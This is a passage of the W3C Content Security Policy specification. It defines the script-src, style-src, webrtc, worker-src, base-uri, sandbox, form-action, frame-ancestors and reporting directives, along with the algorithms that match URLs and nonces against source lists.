#### 6.1.10. `script-src`

The script-src directive restricts the locations from which scripts may be executed. This includes not only URLs loaded directly into `script` elements, but also things like inline script blocks and XSLT stylesheets [XSLT] which can trigger script execution. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "script-src"
directive-value = serialized-source-list

```


The `script-src` directive acts as a default fallback for all script-like destinations (including worker-specific destinations if `worker-src` is not present). Unless granularity is desired `script-src` should be used in favor of `script-src-attr` and `script-src-elem` as in most situations there is no particular reason to have separate lists of permissions for inline event handlers and `script` elements.

The `script-src` directive governs six things:

-
Script requests MUST pass through § 4.1.2 Should request be blocked by Content Security Policy?.

-
Script responses MUST pass through § 4.1.3 Should response to request be blocked by Content Security Policy?.

-
Inline `script` blocks MUST pass through § 4.2.3 Should element’s inline type behavior be blocked by Content Security Policy?. Their behavior will be blocked unless every policy allows inline script, either implicitly by not specifying a `script-src` (or `default-src`) directive, or explicitly, by specifying "`unsafe-inline`", a nonce-source or a hash-source that matches the inline block.

-
The following JavaScript execution sinks are gated on the "`unsafe-eval`" and "`trusted-types-eval`" source expressions:

-
`eval()`

-
`Function()`

-
`setTimeout()` with an initial argument which is not callable.

-
`setInterval()` with an initial argument which is not callable.

Note: If a user agent implements non-standard sinks like `setImmediate()` or `execScript()`, they SHOULD also be gated on "`unsafe-eval`". Note: Since "`unsafe-eval`" acts as a global page flag, `script-src-attr` and `script-src-elem` are not used when performing this check, instead `script-src` (or it’s fallback directive) is always used.

-
The following WebAssembly execution sinks are gated on the "`wasm-unsafe-eval`" or the "`unsafe-eval`" source expressions:

-
`new WebAssembly.Module()`

-
`WebAssembly.compile()`

-
`WebAssembly.compileStreaming()`

-
`WebAssembly.instantiate()`

-
`WebAssembly.instantiateStreaming()`

Note: the "`wasm-unsafe-eval`" source expression is the more specific source expression. In particular, "`unsafe-eval`" permits both compilation (and instantiation) of WebAssembly and, for example, the use of the "`eval`" operation in JavaScript. The "`wasm-unsafe-eval`" source expression only permits WebAssembly and does not affect JavaScript.

-
Navigation to `javascript:` URLs MUST pass through § 4.2.3 Should element’s inline type behavior be blocked by Content Security Policy?. Such navigations will only execute script if every policy allows inline script, as per #3 above.

6.1.10.1.  `script-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `script-src` and policy is "`No`", return "`Allowed`".

-
Return the result of executing § 6.7.1.1 Script directives pre-request check on request, this directive, policy, and self-origin.

6.1.10.2.  `script-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `script-src` and policy is "`No`", return "`Allowed`".

-
Return the result of executing § 6.7.1.2 Script directives post-request check on request, response, this directive, policy, and self-origin.

6.1.10.3.  `script-src` Inline Check
This directive’s inline check algorithm is as follows:

Given an `Element` element, a string type, a policy policy and a string source:

-
Assert: element is not null or type is "`navigation`".

-
Let name be the result of executing § 6.8.2 Get the effective directive for inline checks on type.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `script-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.3.3 Does element match source list for type and source? on element, this directive’s value, type, and source, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.11. `script-src-elem`

The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "script-src-elem"
directive-value = serialized-source-list

```


The script-src-elem directive applies to all script requests and script blocks. Attributes that execute script (inline event handlers) are controlled via `script-src-attr`.

As such, the following differences exist when comparing to `script-src`:

-
`script-src-elem` applies to inline checks whose `|type|` is "`script`" and "`navigation`" (and is ignored for inline checks whose `|type|` is "`script attribute`").

-
`script-src-elem`’s value is not used for JavaScript execution sink checks that are gated on the "`unsafe-eval`" check.

-
`script-src-elem` is not used as a fallback for the `worker-src` directive. The `worker-src` checks still fall back on the `script-src` directive.

6.1.11.1.  `script-src-elem` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `script-src-elem` and policy is "`No`", return "`Allowed`".

-
Return the result of executing § 6.7.1.1 Script directives pre-request check on request, this directive, policy, and self-origin.

6.1.11.2.  `script-src-elem` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `script-src-elem` and policy is "`No`", return "`Allowed`".

-
Return the result of executing § 6.7.1.2 Script directives post-request check on request, response, this directive, policy, and self-origin.

6.1.11.3.  `script-src-elem` Inline Check
This directive’s inline check algorithm is as follows:

Given an `Element` element, a string type, a policy policy and a string source:

-
Assert: element is not null or type is "`navigation`".

-
Let name be the result of executing § 6.8.2 Get the effective directive for inline checks on type.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `script-src-elem`, and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.3.3 Does element match source list for type and source? on element, this directive’s value, type, and source is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.12. `script-src-attr`

The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "script-src-attr"
directive-value = serialized-source-list

```


The script-src-attr directive applies to event handlers and, if present, it will override the `script-src` directive for relevant checks.

6.1.12.1.  `script-src-attr` Inline Check
This directive’s inline check algorithm is as follows:

Given an `Element` element, a string type, a policy policy and a string source:

-
Assert: element is not null or type is "`navigation`".

-
Let name be the result of executing § 6.8.2 Get the effective directive for inline checks on type.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `script-src-attr` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.3.3 Does element match source list for type and source? on element, this directive’s value, type, and source, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.13. `style-src`

The style-src directive restricts the locations from which style may be applied to a `Document`. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "style-src"
directive-value = serialized-source-list

```


The `style-src` directive governs several things:

-
Style requests MUST pass through § 4.1.2 Should request be blocked by Content Security Policy?. This includes:

-
Stylesheet requests originating from a `link` element.

-
Stylesheet requests originating from the `@import` rule.

-
Stylesheet requests originating from a `Link` HTTP response header field [RFC8288].

-
Responses to style requests MUST pass through § 4.1.3 Should response to request be blocked by Content Security Policy?.

-
Inline `style` blocks MUST pass through § 4.2.3 Should element’s inline type behavior be blocked by Content Security Policy?. The styles will be blocked unless every policy allows inline style, either implicitly by not specifying a `style-src` (or `default-src`) directive, or explicitly, by specifying "`unsafe-inline`", a nonce-source or a hash-source that matches the inline block.

-
The following CSS algorithms are gated on the `unsafe-eval` source expression:

-
insert a CSS rule

-
parse a CSS rule,

-
parse a CSS declaration block

-
parse a group of selectors

This would include, for example, all invocations of CSSOM’s various `cssText` setters and `insertRule` methods [CSSOM] [HTML].

 This needs to be better explained. [w3c/webappsec-csp Issue #212]

6.1.13.1.  `style-src` Pre-request Check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `style-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.3 Does nonce match source list? on request’s cryptographic nonce metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.13.2.  `style-src` Post-request Check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `style-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.3 Does nonce match source list? on request’s cryptographic nonce metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.13.3.  `style-src` Inline Check
This directive’s inline check algorithm is as follows:

Given an `Element` element, a string type, a policy policy and a string source:

-
Let name be the result of executing § 6.8.2 Get the effective directive for inline checks on type.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `style-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.3.3 Does element match source list for type and source? on element, this directive’s value, type, and source, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

This directive’s initialization algorithm is as follows:

 Do something interesting to the execution context in order to lock down interesting CSSOM algorithms. I don’t think CSSOM gives us any hooks here, so let’s work with them to put something reasonable together.


#### 6.1.14. `style-src-elem`

The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "style-src-elem"
directive-value = serialized-source-list

```


The style-src-elem directive governs the behaviour of styles except for styles defined in inline attributes.

6.1.14.1.  `style-src-elem` Pre-request Check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `style-src-elem` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.3 Does nonce match source list? on request’s cryptographic nonce metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.14.2.  `style-src-elem` Post-request Check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `style-src-elem` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.3 Does nonce match source list? on request’s cryptographic nonce metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.14.3.  `style-src-elem` Inline Check
This directive’s inline check algorithm is as follows:

Given an `Element` element, a string type, a policy policy and a string source:

-
Let name be the result of executing § 6.8.2 Get the effective directive for inline checks on type.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `style-src-elem` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.3.3 Does element match source list for type and source? on element, this directive’s value, type, and source, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.15. `style-src-attr`

The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "style-src-attr"
directive-value = serialized-source-list

```


The style-src-attr directive governs the behaviour of style attributes.

6.1.15.1.  `style-src-attr` Inline Check
This directive’s inline check algorithm is as follows:

Given an `Element` element, a string type, a policy policy and a string source:

-
Let name be the result of executing § 6.8.2 Get the effective directive for inline checks on type.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `style-src-attr` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.3.3 Does element match source list for type and source? on element, this directive’s value, type, and source, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


### 6.2. Other Directives


#### 6.2.1. `webrtc`

The webrtc directive restricts whether connections may be established via WebRTC. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "webrtc"
directive-value = "'allow'" / "'block'"

```


  Given a page with the following Content Security Policy:

```
Content-Security-Policy: webrtc 'block'

```


No local ICE candidates will be surfaced, as no STUN checks will be made against the ICE server provided to the peer connection negotiated below; No connectivity-checks will be attempted to any remote candidates provided by JS; The connectionState will never transition to "connected" and instead transition directly from its initial state of "new" to "failed" shortly. Attempts to pc.restartIce() will repeat this outcome.


```
 <script>
   const iceServers = [{urls: "stun:stun.l.google.com:19302"}];
   const pc = new RTCPeerConnection({iceServers});
   pc.createDataChannel("");
   const io = new WebSocket('ws://example.com:8080');
   pc.onicecandidate = ({candidate}) => io.send({candidate});
   pc.onnegotiationneeded = async () => {
     await pc.setLocalDescription();
     io.send({description: pc.localDescription});
   };
   io.onmessage = async ({data: {description, candidate}}) => {
     if (description) {
       await pc.setRemoteDescription(description);
       if (description.type == "offer") {
         await pc.setLocalDescription();
         io.send({description: pc.localDescription});
       }
     } else if (candidate) await pc.addIceCandidate(candidate);
   };
</script>

```


6.2.1.1.  `webrtc` Pre-connect Check
This directive’s webrtc pre-connect check is as follows:

-
If this directive’s value contains a single item which is an ASCII case-insensitive match for the string "`'allow'`", return "`Allowed`".

-
Return "`Blocked`".


#### 6.2.2. `worker-src`

The worker-src directive restricts the URLs which may be loaded as a `Worker`, `SharedWorker`, or `ServiceWorker`. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "worker-src"
directive-value = serialized-source-list

```


  Given a page with the following Content Security Policy:

```
Content-Security-Policy: worker-src https://example.com/

```


Fetches for the following code will return a network errors, as the URL provided do not match `worker-src`’s source list:


```
<script>
  var blockedWorker = new Worker("data:application/javascript,...");
  blockedWorker = new SharedWorker("https://example.org/");
  navigator.serviceWorker.register('https://example.org/sw.js');
</script>

```


6.2.2.1.  `worker-src` Pre-request Check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `worker-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.2.2.2.  `worker-src` Post-request Check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `worker-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


### 6.3.  Document Directives

The following directives govern the properties of a document or worker environment to which a policy applies.


#### 6.3.1. `base-uri`

The base-uri directive restricts the `URL`s which can be used in a `Document`’s `base` element. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "base-uri"
directive-value = serialized-source-list

```


The following algorithm is called during HTML’s set the frozen base url algorithm in order to monitor and enforce this directive:

6.3.1.1.  Is base allowed for document?
Given a `URL` base, and a `Document` document, this algorithm returns "`Allowed`" if base may be used as the value of a `base` element’s `href` attribute, and "`Blocked`" otherwise:

-
Let CSP list be document’s global object’s csp list

-
For each policy of CSP list’s policies:

-
Let source list be null.

-
If a directive whose name is "`base-uri`" is present in policy’s directive set, set source list to that directive’s value.

-
If source list is null, skip to the next policy.

-
If the result of executing § 6.7.2.7 Does url match source list in origin with redirect count? on base, source list, CSP list’s self-origin, and `0` is "`Does Not Match`":

-
Let violation be the result of executing § 2.4.1 Create a violation object for global, policy, and directive on document’s global object, policy, and "`base-uri`".

-
Set violation’s resource to "`inline`".

-
Execute § 5.5 Report a violation on violation.

-
If policy’s disposition is "`enforce`", return "`Blocked`".

Note: We compare against the fallback base URL in order to deal correctly with things like an iframe `srcdoc` `Document` which has been sandboxed into an opaque origin.

-
Return "`Allowed`".


#### 6.3.2. `sandbox`

The sandbox directive specifies an HTML sandbox policy which the user agent will apply to a resource, just as though it had been included in an `iframe` with a `sandbox` property.

The directive’s syntax is described by the following ABNF grammar, with the additional requirement that each token value MUST be one of the keywords defined by HTML specification as allowed values for the `iframe` `sandbox` attribute [HTML].


```
directive-name  = "sandbox"
directive-value = "" / token *( required-ascii-whitespace token )

```


This directive has no reporting requirements; it will be ignored entirely when delivered in a `Content-Security-Policy-Report-Only` header, or within a `meta` element.

6.3.2.1.  `sandbox` Initialization
This directive’s initialization algorithm is responsible for checking whether a worker is allowed to run according to the `sandbox` values present in its policies as follows:

Note: The sandbox directive is also responsible for adjusting a `Document`’s active sandboxing flag set via the CSP-derived sandboxing flags.

Given a `Document` or global object context and a policy policy:

-
If policy’s disposition is not "`enforce`", or context is not a `WorkerGlobalScope`, then abort this algorithm.

-
Let sandboxing flag set be a new sandboxing flag set.

-
Parse a sandboxing directive using this directive’s value as the input, and sandboxing flag set as the output.

-
If sandboxing flag set contains either the sandboxed scripts browsing context flag or the sandboxed origin browsing context flag flags, return "`Blocked`".

Note: This will need to change if we allow Workers to be sandboxed into unique origins, which seems like a pretty reasonable thing to do.

-
Return "`Allowed`".


### 6.4.  Navigation Directives


#### 6.4.1. `form-action`

The form-action directive restricts the `URL`s which can be used as the target of a form submissions from a given context. The directive’s syntax is described by the following ABNF grammar:


```
directive-name  = "form-action"
directive-value = serialized-source-list

```


6.4.1.1.  `form-action` Pre-Navigation Check
Given a request request, a string navigation type ("`form-submission`" or "`other`"), a policy policy, and an origin self-origin, this algorithm returns "`Blocked`" if a form submission violates the `form-action` directive’s constraints, and "`Allowed`" otherwise. This constitutes the `form-action` directive’s pre-navigation check:

-
Assert: policy is unused in this algorithm.

-
If navigation type is "`form-submission`":

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.4.2. `frame-ancestors`

The frame-ancestors directive restricts the `URL`s which can embed the resource using `frame`, `iframe`, `object`, or `embed`. Resources can use this directive to avoid many UI Redressing [UISECURITY] attacks, by avoiding the risk of being embedded into potentially hostile contexts.

The directive’s syntax is described by the following ABNF grammar:


```
directive-name  = "frame-ancestors"
directive-value = ancestor-source-list

ancestor-source-list = ( ancestor-source *( required-ascii-whitespace ancestor-source) ) / "'none'"
ancestor-source      = scheme-source / host-source / "'self'"

```


The `frame-ancestors` directive MUST be ignored when contained in a policy declared via a `meta` element.

Note: The `frame-ancestors` directive’s syntax is similar to a source list, but `frame-ancestors` will not fall back to the `default-src` directive’s value if one is specified. That is, a policy that declares `default-src 'none'` will still allow the resource to be embedded by anyone.

6.4.2.1.  `frame-ancestors` Navigation Response Check
Given a request request, a string navigation type ("`form-submission`" or "`other`"), a response navigation response, a navigable target, a string check type ("`source`" or "`response`"), a policy policy, and an origin self-origin, this algorithm returns "`Blocked`" if one or more of the ancestors of target violate the `frame-ancestors` directive delivered with the response, and "`Allowed`" otherwise. This constitutes the `frame-ancestors` directive’s navigation response check:

-
If navigation response’s URL is local, return "`Allowed`".

-
Assert: request, navigation response, and navigation type, are unused from this point forward in this algorithm, as `frame-ancestors` is concerned only with navigation response’s frame-ancestors directive.

-
If check type is "`source`", return "`Allowed`".

Note: The 'frame-ancestors' directive is relevant only to the target navigable and it has no impact on the request’s context.

-
If target is not a child navigable, return "`Allowed`".

-
Let current be target.

-
While current is a child navigable:

-
Let document be current’s container document.

-
Let origin be the result of executing the URL parser on the ASCII serialization of document’s origin.

-
If § 6.7.2.7 Does url match source list in origin with redirect count? returns `Does Not Match` when executed upon origin, this directive’s value, self-origin, and `0`, return "`Blocked`".

-
Set current to document’s node navigable.

-
Return "`Allowed`".

6.4.2.2.  Relation to ````X-Frame-Options````
This directive is similar to the ````X-Frame-Options```` HTTP response header. The `'none'` source expression is roughly equivalent to that header’s ``DENY``, and `'self'` to that header’s ``SAMEORIGIN``. [HTML]

In order to allow backwards-compatible deployment, the `frame-ancestors` directive overrides the ````X-Frame-Options```` header. If a resource is delivered with a policy that includes a directive named `frame-ancestors` and whose disposition is "`enforce`", then the ````X-Frame-Options```` header will be ignored, per HTML’s processing model.


### 6.5.  Reporting Directives

Various algorithms in this document hook into the reporting process by constructing a violation object via § 2.4.2 Create a violation object for request, and policy. or § 2.4.1 Create a violation object for global, policy, and directive, and passing that object to § 5.5 Report a violation to deliver the report.


#### 6.5.1. `report-uri`

 Note: The `report-uri` directive is deprecated. Please use the `report-to` directive instead. If the latter directive is present, this directive will be ignored. To ensure backwards compatibility, we suggest specifying both, like this:


```
Content-Security-Policy: ...; report-uri https://endpoint.com; report-to groupname

```


The `report-uri` directive defines a set of endpoints to which csp violation reports will be sent when particular behaviors are prevented.


```
directive-name  = "report-uri"
directive-value = uri-reference *( required-ascii-whitespace uri-reference )

; The uri-reference grammar is defined in Section 4.1 of RFC 3986.

```


The directive has no effect in and of itself, but only gains meaning in combination with other directives.


#### 6.5.2. `report-to`

The `report-to` directive defines a reporting endpoint to which violation reports ought to be sent [REPORTING]. The directive’s behavior is defined in § 5.5 Report a violation. The directive’s name and value are described by the following ABNF:


```
directive-name  = "report-to"
directive-value = token

```


### 6.6.  Directives Defined in Other Documents

This document defines a core set of directives, and sets up a framework for modular extension by other specifications. At the time this document was produced, the following stable documents extend CSP:

-
[MIX] defines `block-all-mixed-content`

-
[UPGRADE-INSECURE-REQUESTS] defines `upgrade-insecure-requests`

Extensions to CSP MUST register themselves via the process outlined in [RFC7762]. In particular, note the criteria discussed in Section 4.2 of that document.

New directives SHOULD use the pre-request check, post-request check, and initialization hooks in order to integrate themselves into Fetch and HTML.


### 6.7. Matching Algorithms


#### 6.7.1. Script directive checks

6.7.1.1.  Script directives pre-request check
Given a request request, a directive directive, a policy policy, and an origin self-origin:

-
If request’s destination is script-like:

-
If the result of executing § 6.7.2.3 Does nonce match source list? on request’s cryptographic nonce metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If the result of executing § 6.7.2.4 Does integrity metadata match source list? on request’s integrity metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If directive’s value contains a source expression that is an ASCII case-insensitive match for the "`'strict-dynamic'`" keyword-source:

-
If the request’s parser metadata is "parser-inserted", return "`Blocked`".

Otherwise, return "`Allowed`".

Note: "`'strict-dynamic'`" is explained in more detail in § 8.2 Usage of "'strict-dynamic'".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.7.1.2.  Script directives post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a directive directive, a policy policy, and an origin self-origin:

Note: This check needs both request and response as input parameters since if request’s cryptographic nonce metadata or integrity metadata matches, then the script is allowed to load and the check of whether response’s url matches the source list is skipped.

-
If request’s destination is script-like:

-
Call potentially report hash with response, request, directive and policy.

-
If the result of executing § 6.7.2.3 Does nonce match source list? on request’s cryptographic nonce metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If the result of executing § 6.7.2.4 Does integrity metadata match source list? on request’s integrity metadata and this directive’s value is "`Matches`", return "`Allowed`".

-
If directive’s value contains a source expression that is an ASCII case-insensitive match for the "`'strict-dynamic'`" keyword-source:

-
If the request’s parser metadata is "parser-inserted", return "`Blocked`".

Otherwise, return "`Allowed`".

Note: "`'strict-dynamic'`" is explained in more detail in § 8.2 Usage of "'strict-dynamic'".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.7.2. URL Matching

6.7.2.1.  Does request violate policy?
Given a request request, a policy policy, and an origin self-origin, this algorithm returns the violated directive if the request violates the policy, and "`Does Not Violate`" otherwise.

-
If request’s initiator is "`prefetch`", then return the result of executing § 6.7.2.2 Does resource hint request violate policy? on request, policy, and self-origin.

-
Let violates be "`Does Not Violate`".

-
For each directive of policy:

-
Let result be the result of executing directive’s pre-request check on request, policy, and self-origin.

-
If result is "`Blocked`", then let violates be directive.

-
Return violates.

6.7.2.2.  Does resource hint request violate policy?
Given a request request,a policy policy, and an origin self-origin, this algorithm returns the default directive if the resource-hint request violates all the policies, and "`Does Not Violate`" otherwise.

-
Let defaultDirective be policy’s first directive whose name is "`default-src`".

-
If defaultDirective does not exist, return "`Does Not Violate`".

-
For each directive of policy:

-
If directive’s name is not one of the following:

-
`child-src`

-
`connect-src`

-
`font-src`

-
`frame-src`

-
`img-src`

-
`manifest-src`

-
`media-src`

-
`object-src`

-
`script-src`

-
`script-src-elem`

-
`style-src`

-
`style-src-elem`

-
`worker-src`

then continue.

-
Assert: directive’s value is a source list.

-
Let result be the result of executing § 6.7.2.5 Does request match source list? on request, directive’s value, and self-origin.

-
If result is "`Allowed`", then return "`Does Not Violate`".

-
Return defaultDirective.

6.7.2.3.  Does nonce match source list?
Given a request’s cryptographic nonce metadata nonce and a source list source list, this algorithm returns "`Matches`" if the nonce matches one or more source expressions in the list, and "`Does Not Match`" otherwise:

-
Assert: source list is not null.

-
If nonce is the empty string, return "`Does Not Match`".

-
For each expression of source list:

-
If expression matches the `nonce-source` grammar, and nonce is identical to expression’s `base64-value` part, return "`Matches`".

-
Return "`Does Not Match`".

6.7.2.4.  Does integrity metadata match source list?
Given a request’s integrity metadata integrity metadata and a source list source list, this algorithm returns "`Matches`" if the integrity metadata matches one or more source expressions in the list, and "`Does Not Match`" otherwise:

-
Assert: source list is not null.

-
Let integrity expressions be the set of source expressions in source list that match the hash-source grammar.

-
If integrity expressions is empty, return "`Does Not Match`".

-
Let integrity sources be the result of parsing metadata given integrity metadata. [SRI]

-
If integrity sources is "`no metadata`" or an empty set, return "`Does Not Match`".

-
For each source of integrity sources:

-
If integrity expressions does not contain a source expression whose hash-algorithm is an ASCII case-insensitive match for source’s hash-algorithm, and whose base64-value is identical to source’s `base64-value`, return "`Does Not Match`".

-
Return "`Matches`".

Note: Here, we verify only whether the integrity metadata is a non-empty subset of the hash-source sources in source list. We rely on the browser’s enforcement of Subresource Integrity [SRI] to block non-matching resources upon response.

6.7.2.5.  Does request match source list?
Given a request request, a source list source list, and an origin self-origin, this algorithm returns the result of executing § 6.7.2.7 Does url match source list in origin with redirect count? on request’s current url, source list, self-origin, and request’s redirect count.

Note: This is generally used in directives' pre-request check algorithms to verify that a given request is reasonable.

6.7.2.6.  Does response to request match source list?
Given a response response, a request request, a source list source list, and an origin self-origin, this algorithm returns the result of executing § 6.7.2.7 Does url match source list in origin with redirect count? on response’s url, source list, self-origin, and request’s redirect count.

Note: This is generally used in directives' post-request check algorithms to verify that a given response is reasonable.

6.7.2.7.  Does url match source list in origin with redirect count?
Given a `URL` url, a source list source list, an origin origin, and a number redirect count, this algorithm returns "`Matches`" if the URL matches one or more source expressions in source list, or "`Does Not Match`" otherwise:

-
Assert: source list is not null.

-
If source list is empty, return "`Does Not Match`".

-
If source list’s size is 1, and source list[0] is an ASCII case-insensitive match for the string "`'none'`", return "`Does Not Match`".

Note: An empty source list (that is, a directive without a value: `script-src`, as opposed to `script-src host1`) is equivalent to a source list containing `'none'`, and will not match any URL.

Note: The `'none'` keyword has no effect when other source expressions are present. That is, the list « `'none'` » does not match any URL. A list consisting of « `'none'`, `https://example.com` », on the other hand, would match `https://example.com/`.

-
For each expression of source list:

-
If § 6.7.2.8 Does url match expression in origin with redirect count? returns "`Matches`" when executed upon url, expression, origin, and redirect count, return "`Matches`".

-
Return "`Does Not Match`".

6.7.2.8.  Does url match expression in origin with redirect count?
Given a `URL` url, a source expression expression, an origin origin, and a number redirect count, this algorithm returns "`Matches`" if url matches expression, and "`Does Not Match`" otherwise.

Note: origin is the origin of the resource relative to which the expression should be resolved. "`'self'`", for instance, will have distinct meaning depending on that bit of context.

-
If expression is the string "*", return "`Matches`" if one or more of the following conditions is met:

-
url’s scheme is an HTTP(S) scheme.

-
url’s scheme is the same as origin’s scheme.

Note: This logic means that in order to allow a resource from a non-HTTP(S) scheme, it has to be either explicitly specified (e.g. `default-src * data: custom-scheme-1: custom-scheme-2:`), or the protected resource must be loaded from the same scheme.

-
If expression matches the `scheme-source` or `host-source` grammar:

-
If expression has a `scheme-part`, and it does not `scheme-part` match url’s scheme, return "`Does Not Match`".

-
If expression matches the `scheme-source` grammar, return "`Matches`".

-
If expression matches the `host-source` grammar:

-
If url’s `host` is null, return "`Does Not Match`".

-
If expression does not have a `scheme-part`, and origin’s scheme does not `scheme-part` match url’s scheme, return "`Does Not Match`".

Note: As with `scheme-part` above, we allow schemeless `host-source` expressions to be upgraded from insecure schemes to secure schemes.

-
If expression’s `host-part` does not `host-part` match url’s `host`, return "`Does Not Match`".

-
Let port-part be expression’s `port-part` if present, and null otherwise.

-
If port-part does not `port-part` match url, return "`Does Not Match`".

-
If expression contains a non-empty `path-part`, and redirect count is 0, then:

-
Let path be the result of running the URL path serializer on url.

-
If expression’s `path-part` does not `path-part` match path, return "`Does Not Match`".

-
Return "`Matches`".

-
If expression is an ASCII case-insensitive match for "`'self'`", then:

-
If url’s scheme is "`blob`", return "`Does Not Match`".

-
Return "`Matches`" if one or more of the following conditions is met:

-
origin and url’s origin are same origin

-
origin’s `host` is the same as url’s `host`, origin’s `port` and url’s `port` are either the same or the default ports for their respective schemes, and one or more of the following conditions is met:

-
url’s scheme is "`https`" or "`wss`"

-
origin’s scheme is "`http`" and url’s scheme is "`http`" or "`ws`"

Note: Like the `scheme-part` logic above, the "`'self'`" matching algorithm allows upgrades to secure schemes when it is safe to do so. We limit these upgrades to endpoints running on the default port for a particular scheme or a port that matches the origin of the protected resource, as this seems sufficient to deal with upgrades that can be reasonably expected to succeed.

-
Return "`Does Not Match`".

6.7.2.9.  `scheme-part` matching
An ASCII string `scheme-part` matches another ASCII string if a CSP source expression that contained the first as a `scheme-part` could potentially match a URL containing the latter as a scheme. For example, we say that "http" `scheme-part` matches "https".

Note: The matching relation is asymmetric. For example, the source expressions `https:` and `https://example.com/` do not match the URL `http://example.com/`. We always allow a secure upgrade from an explicitly insecure expression. `script-src http:` is treated as equivalent to `script-src http: https:`, `script-src http://example.com` to `script-src http://example.com https://example.com`, and `connect-src ws:` to `connect-src ws: wss:`.

